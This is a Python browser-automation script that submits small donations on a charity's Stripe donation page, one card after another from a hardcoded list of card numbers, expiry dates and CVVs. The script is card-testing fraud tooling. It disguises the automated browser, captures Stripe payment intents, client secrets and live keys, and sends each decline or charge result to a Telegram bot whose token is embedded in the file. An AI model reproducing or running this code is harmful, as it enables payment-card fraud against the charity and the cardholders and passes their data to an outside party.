#!/usr/bin/env python3
# ============================================================
#  khair_test.py — v5
#  Fixed: wait 5s after click, screenshot on confirm, reload for next card
# ============================================================

import os
import re
import json
import time
import asyncio
import httpx

from playwright.async_api import async_playwright

KHAIR_URL = "https://khair-relief.org/donations/qurbans/"
SCREENSHOT_DIR = "screenshots"

TG_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
TG_CHAT_ID = "6843321125"

TEST_CARDS = [
    "5331030162573089|08|2028|656",
    "5104040287872188|12|2027|951",
]

DONOR = {
    "first_name": "Brop",
    "last_name": "Wafa",
    "email": "wafabro6576@gmail.com",
    "amount": "5",
    "country": "US",
    "postal_code": "90011",
}

captured = {
    "pi_id": None, "client_secret": None, "pk_live": None,
    "confirm_responses": [], "create_requests": [], "confirm_requests": [],
}
confirm_responses = []


def log(msg):
    print(f"[KHAIR] {msg}", flush=True)


async def tg_send_text(text):
    try:
        async with httpx.AsyncClient(timeout=30) as client:
            await client.post(f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                              data={"chat_id": TG_CHAT_ID, "text": text[:4000]})
    except Exception:
        pass


async def tg_send_photo(path, caption=""):
    try:
        async with httpx.AsyncClient(timeout=60) as client:
            with open(path, "rb") as f:
                await client.post(f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendPhoto",
                                  files={"photo": f},
                                  data={"chat_id": TG_CHAT_ID, "caption": caption[:1000]})
    except Exception:
        pass


async def shot(page, name, caption=""):
    try:
        os.makedirs(SCREENSHOT_DIR, exist_ok=True)
        path = os.path.join(SCREENSHOT_DIR, f"{name}_{int(time.time())}.png")
        await page.screenshot(path=path, full_page=True)
        log(f"shot → {name}")
        await tg_send_photo(path, caption or name)
        return path
    except Exception as e:
        log(f"shot err: {e}")


async def find_stripe_iframes(page):
    card = exp = cvc = None
    for f in page.frames:
        try:
            if card is None and await f.locator('input[name="cardNumber"], input[autocomplete="cc-number"]').count() > 0:
                card = f
            if exp is None and await f.locator('input[name="cardExpiry"], input[autocomplete="cc-exp"]').count() > 0:
                exp = f
            if cvc is None and await f.locator('input[name="cardCvc"], input[autocomplete="cc-csc"]').count() > 0:
                cvc = f
        except Exception:
            continue
    return card, exp, cvc


async def type_in(page, frame, selectors, value):
    for sel in selectors:
        try:
            loc = frame.locator(sel).first
            if await loc.count() > 0:
                await loc.click()
                await page.wait_for_timeout(300)
                await page.keyboard.press("Control+A")
                await page.keyboard.press("Delete")
                await page.wait_for_timeout(200)
                await page.keyboard.type(value, delay=100)
                await page.keyboard.press("Tab")
                await page.wait_for_timeout(400)
                return True
        except Exception:
            continue
    return False


async def main():
    await tg_send_text("🚀 Khair v5 — wait 5s + screenshot on confirm + reload for next card")
    log("start")

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(headless=True, args=[
            "--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage",
            "--disable-gpu", "--disable-blink-features=AutomationControlled",
            "--window-size=430,932",
        ])
        try:
            ctx = await browser.new_context(
                user_agent=("Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                            "(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36"),
                viewport={"width": 430, "height": 932},
                locale="en-US", timezone_id="America/New_York",
                is_mobile=True, has_touch=True, device_scale_factor=2,
            )
            await ctx.add_init_script("""
                Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
            """)
            page = await ctx.new_page()

            async def on_request(req):
                url = req.url
                try:
                    if "api.stripe.com/v1/payment_intents" in url and req.method == "POST" and "/confirm" not in url:
                        pd = req.post_data or ""
                        captured["create_requests"].append(pd[:1500])
                        log("→ CREATE payment_intents")
                        await tg_send_text(f"→ CREATE pi\n{pd[:400]}")
                    if "api.stripe.com/v1/payment_intents" in url and "/confirm" in url and req.method == "POST":
                        pd = req.post_data or ""
                        captured["confirm_requests"].append(pd[:1500])
                        m = re.search(r'client_secret=([^&]+)', pd)
                        if m:
                            captured["client_secret"] = m.group(1)
                        m2 = re.search(r'payment_intents/(pi_[a-zA-Z0-9]+)/confirm', url)
                        if m2:
                            captured["pi_id"] = m2.group(1)
                        log(f"→ CONFIRM pi={captured['pi_id']}")
                        await tg_send_text(f"→ CONFIRM pi={captured['pi_id']}")
                    m = re.search(r'pk_live_[A-Za-z0-9]+', url)
                    if m and not captured["pk_live"]:
                        captured["pk_live"] = m.group(0)
                        log(f"✓ pk_live: {captured['pk_live'][:50]}...")
                except Exception as e:
                    log(f"on_request err: {e}")

            async def on_response(resp):
                url = resp.url
                try:
                    if "api.stripe.com/v1/payment_intents" in url and "/confirm" not in url:
                        txt = await resp.text()
                        try:
                            j = json.loads(txt)
                            if j.get("id", "").startswith("pi_"):
                                captured["pi_id"] = j["id"]
                                captured["client_secret"] = j.get("client_secret", "")
                                log(f"✓ CREATE pi={j['id']} amount={j.get('amount')} {j.get('currency')}")
                                await tg_send_text(
                                    f"✓ CREATE pi\n"
                                    f"pi: {j['id']}\n"
                                    f"amount: {j.get('amount')} {j.get('currency')}\n"
                                    f"secret: {j.get('client_secret','')[:60]}...\n"
                                    f"desc: {j.get('description')}"
                                )
                        except Exception:
                            pass

                    if "api.stripe.com/v1/payment_intents" in url and "/confirm" in url:
                        txt = await resp.text()
                        confirm_responses.append({"status": resp.status, "body": txt[:2000]})
                        # screenshot فوراً بعد ما confirm يرد
                        try:
                            await shot(page, f"confirm_{len(confirm_responses)}",
                                       f"confirm #{len(confirm_responses)} (status {resp.status})")
                        except Exception as e:
                            log(f"shot confirm err: {e}")
                        try:
                            j = json.loads(txt)
                            if "error" in j:
                                err = j["error"]
                                log(f"✓ CONFIRM ERROR: {err.get('code')} / {err.get('decline_code')} / {err.get('message')}")
                                await tg_send_text(
                                    f"✓ CONFIRM ERROR ({resp.status})\n"
                                    f"code: {err.get('code')}\n"
                                    f"decline: {err.get('decline_code')}\n"
                                    f"msg: {err.get('message')}\n"
                                    f"pi: {err.get('payment_intent', {}).get('id')}\n"
                                    f"status: {err.get('payment_intent', {}).get('status')}"
                                )
                            else:
                                status = j.get("status")
                                log(f"✓ CONFIRM OK: status={status} pi={j.get('id')}")
                                await tg_send_text(
                                    f"✓ CONFIRM OK ({resp.status})\n"
                                    f"pi: {j.get('id')}\n"
                                    f"status: {status}\n"
                                    f"amount: {j.get('amount')} {j.get('currency')}"
                                )
                        except Exception:
                            await tg_send_text(f"✓ CONFIRM raw: {txt[:500]}")
                except Exception as e:
                    log(f"on_response err: {e}")

            page.on("request", on_request)
            page.on("response", on_response)

            # ═══════════════════ CARD LOOP ═══════════════════
            for card_idx, card_full in enumerate(TEST_CARDS):
                parts = card_full.split("|")
                cc, mm, yy, cvv = parts[0], parts[1], parts[2][-2:], parts[3]
                log(f"\n=== CARD {card_idx+1}: {cc[:6]}****{cc[-4:]} ===")
                await tg_send_text(f"\n=== CARD {card_idx+1}: {cc[:6]}****{cc[-4:]} ===")

                # ═══════════════════ RELOAD PAGE ═══════════════════
                log(f"card {card_idx+1} — loading page")
                await page.goto(KHAIR_URL, wait_until="domcontentloaded", timeout=60000)
                await page.wait_for_timeout(8000)
                await shot(page, f"01_card{card_idx+1}_loaded", f"01 — card {card_idx+1} loaded")

                # ═══════════════════ FIND GIVEWP FRAME ═══════════════════
                log("finding GiveWP frame...")
                give_frame = None
                for _ in range(40):
                    for f in page.frames:
                        if "givewp-route=donation-form-view" in (f.url or ""):
                            give_frame = f
                            break
                    if give_frame:
                        break
                    await page.wait_for_timeout(500)

                if not give_frame:
                    await tg_send_text("❌ GiveWP iframe not found")
                    continue
                log("✓ GiveWP iframe")
                await page.wait_for_timeout(4000)
                await shot(page, f"02_card{card_idx+1}_form", f"02 — card {card_idx+1} form")

                # ═══════════════════ STEP 1: AMOUNT (5) ═══════════════════
                log("fill amount = 5")
                amt_done = False
                for sel in ['button:has-text("A$5")', 'label:has-text("A$5")',
                            'input[placeholder*="custom" i]', 'input[placeholder*="amount" i]',
                            'input[type="number"]']:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.scroll_into_view_if_needed()
                            await loc.click()
                            await give_frame.wait_for_timeout(400)
                            if sel.startswith("input"):
                                await loc.fill("")
                                await loc.type("5", delay=100)
                            amt_done = True
                            log(f"✓ amount: {sel}")
                            break
                    except Exception:
                        continue
                if not amt_done:
                    try:
                        inp = give_frame.locator('input[type="number"]').first
                        if await inp.count() > 0:
                            await inp.fill("5")
                            amt_done = True
                    except Exception:
                        pass
                await give_frame.wait_for_timeout(1500)

                # ═══════════════════ STEP 2: NAME + EMAIL ═══════════════════
                log("fill name + email")
                for sel, val in [('input[name="firstName"]', DONOR["first_name"]),
                                 ('input[name="lastName"]', DONOR["last_name"]),
                                 ('input[name="email"]', DONOR["email"])]:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click()
                            await give_frame.wait_for_timeout(100)
                            await loc.fill("")
                            await loc.type(val, delay=60)
                            log(f"✓ {sel}")
                    except Exception as e:
                        log(f"fill {sel} err: {e}")
                await page.wait_for_timeout(2000)
                await shot(page, f"03_card{card_idx+1}_filled", f"03 — card {card_idx+1} form filled")

                # ═══════════════════ STEP 3: WAIT FOR STRIPE ═══════════════════
                log("wait for Stripe Payment Element...")
                await page.wait_for_timeout(5000)

                card_frame = exp_frame = cvc_frame = None
                for attempt in range(60):
                    card_frame, exp_frame, cvc_frame = await find_stripe_iframes(page)
                    if card_frame and exp_frame and cvc_frame:
                        log(f"✓ Stripe iframes found: card={bool(card_frame)} exp={bool(exp_frame)} cvc={bool(cvc_frame)}")
                        break
                    if attempt % 10 == 0:
                        log(f"waiting stripe... card={bool(card_frame)} exp={bool(exp_frame)} cvc={bool(cvc_frame)}")
                    await page.wait_for_timeout(1000)

                if not (card_frame and exp_frame and cvc_frame):
                    log("❌ Stripe iframes not found")
                    await tg_send_text(f"❌ Stripe iframes missing: card={bool(card_frame)} exp={bool(exp_frame)} cvc={bool(cvc_frame)}")
                    for f in page.frames:
                        await tg_send_text(f"frame: {f.url[:150]}")
                    await shot(page, f"04_card{card_idx+1}_no_stripe", f"04 — card {card_idx+1} no stripe")
                    continue

                await page.wait_for_timeout(2000)
                await shot(page, f"04_card{card_idx+1}_stripe_ready", f"04 — card {card_idx+1} stripe ready")

                # ═══════════════════ STEP 4: FILL CARD ═══════════════════
                ok1 = await type_in(page, card_frame,
                    ['input[name="cardNumber"]', 'input[autocomplete="cc-number"]'], cc)
                await page.wait_for_timeout(500)
                ok2 = await type_in(page, exp_frame,
                    ['input[name="cardExpiry"]', 'input[autocomplete="cc-exp"]'], f"{mm}/{yy}")
                await page.wait_for_timeout(500)
                ok3 = await type_in(page, cvc_frame,
                    ['input[name="cardCvc"]', 'input[autocomplete="cc-csc"]'], cvv)
                await page.wait_for_timeout(500)

                log(f"typed: card={ok1} exp={ok2} cvc={ok3}")
                await tg_send_text(f"typed: card={ok1} exp={ok2} cvc={ok3}")
                await page.wait_for_timeout(1500)
                await shot(page, f"05_card{card_idx+1}_typed", f"05 — card {card_idx+1} typed")

                # ═══════════════════ STEP 5: CLICK DONATE NOW ═══════════════════
                log("click Donate Now")
                clicked = False
                for sel in ['button[type="submit"]:has-text("Donate now")',
                            'button:has-text("Donate now")',
                            'button[type="submit"]:has-text("Donate Now")',
                            'button:has-text("Donate Now")']:
                    try:
                        btn = give_frame.locator(sel).first
                        if await btn.count() > 0 and await btn.is_enabled():
                            await btn.click(timeout=10000)
                            log(f"✓ clicked: {sel}")
                            clicked = True
                            break
                    except Exception:
                        continue

                if not clicked:
                    log("❌ donate btn not found")
                    await shot(page, f"06_card{card_idx+1}_no_btn", f"06 — card {card_idx+1} no btn")
                    continue

                # ═══════════════════ STEP 6: WAIT 5s BEFORE SCREENSHOT ═══════════════════
                log("wait 5s before screenshot (confirm in flight)...")
                await page.wait_for_timeout(5000)
                await shot(page, f"06_card{card_idx+1}_after_click", f"06 — card {card_idx+1} after click (5s wait)")

                # ═══════════════════ STEP 7: WAIT FOR CONFIRM RESPONSE ═══════════════════
                log("waiting for confirm response (up to 60s)...")
                await tg_send_text("⏳ waiting for confirm (60s)...")
                before = len(confirm_responses)
                for i in range(120):
                    await page.wait_for_timeout(500)
                    if len(confirm_responses) > before:
                        log(f"✓ confirm received at {i*500}ms")
                        break
                    if i % 20 == 0 and i > 0:
                        log(f"waiting... {i*500}ms")
                        await shot(page, f"07_card{card_idx+1}_wait_{i*500}ms",
                                   f"07 — card {card_idx+1} waiting ({i*500}ms)")

                # ═══════════════════ STEP 8: AFTER CONFIRM SCREENSHOT ═══════════════════
                await page.wait_for_timeout(1000)
                await shot(page, f"08_card{card_idx+1}_after_confirm", f"08 — card {card_idx+1} after confirm")

                # ═══════════════════ STEP 9: CHECK RESULT ═══════════════════
                cur_url = page.url or ""
                if "givewp-receipt-id" in cur_url:
                    log("✓ CHARGE — receipt in URL")
                    await tg_send_text(f"✓ CHARGE — {cur_url[:200]}")
                    break

                if len(confirm_responses) > before:
                    r = confirm_responses[-1]
                    log(f"confirm: {r['status']}")
                    await tg_send_text(f"confirm #{card_idx+1} ({r['status']}):\n{r['body'][:800]}")

                # ═══════════════════ STEP 10: NEXT CARD — RELOAD PAGE ═══════════════════
                log(f"card {card_idx+1} done — reloading for card {card_idx+2}")
                await tg_send_text(f"card {card_idx+1} done — reload for next")
                await page.wait_for_timeout(2000)

            # ═══════════════════ FINAL SUMMARY ═══════════════════
            summary = {
                "pi_id": captured["pi_id"],
                "client_secret": captured["client_secret"][:80] if captured["client_secret"] else None,
                "pk_live": captured["pk_live"][:80] if captured["pk_live"] else None,
                "confirm_count": len(confirm_responses),
                "create_count": len(captured["create_requests"]),
            }
            log(f"FINAL: {json.dumps(summary, indent=2)}")
            await tg_send_text(f"=== FINAL ===\n{json.dumps(summary, indent=2)}")
            await tg_send_text("✅ Test complete")

        except Exception as e:
            log(f"❌ exception: {e}")
            await tg_send_text(f"❌ Exception: {e}")
        finally:
            await browser.close()


if __name__ == "__main__":
    asyncio.run(main())
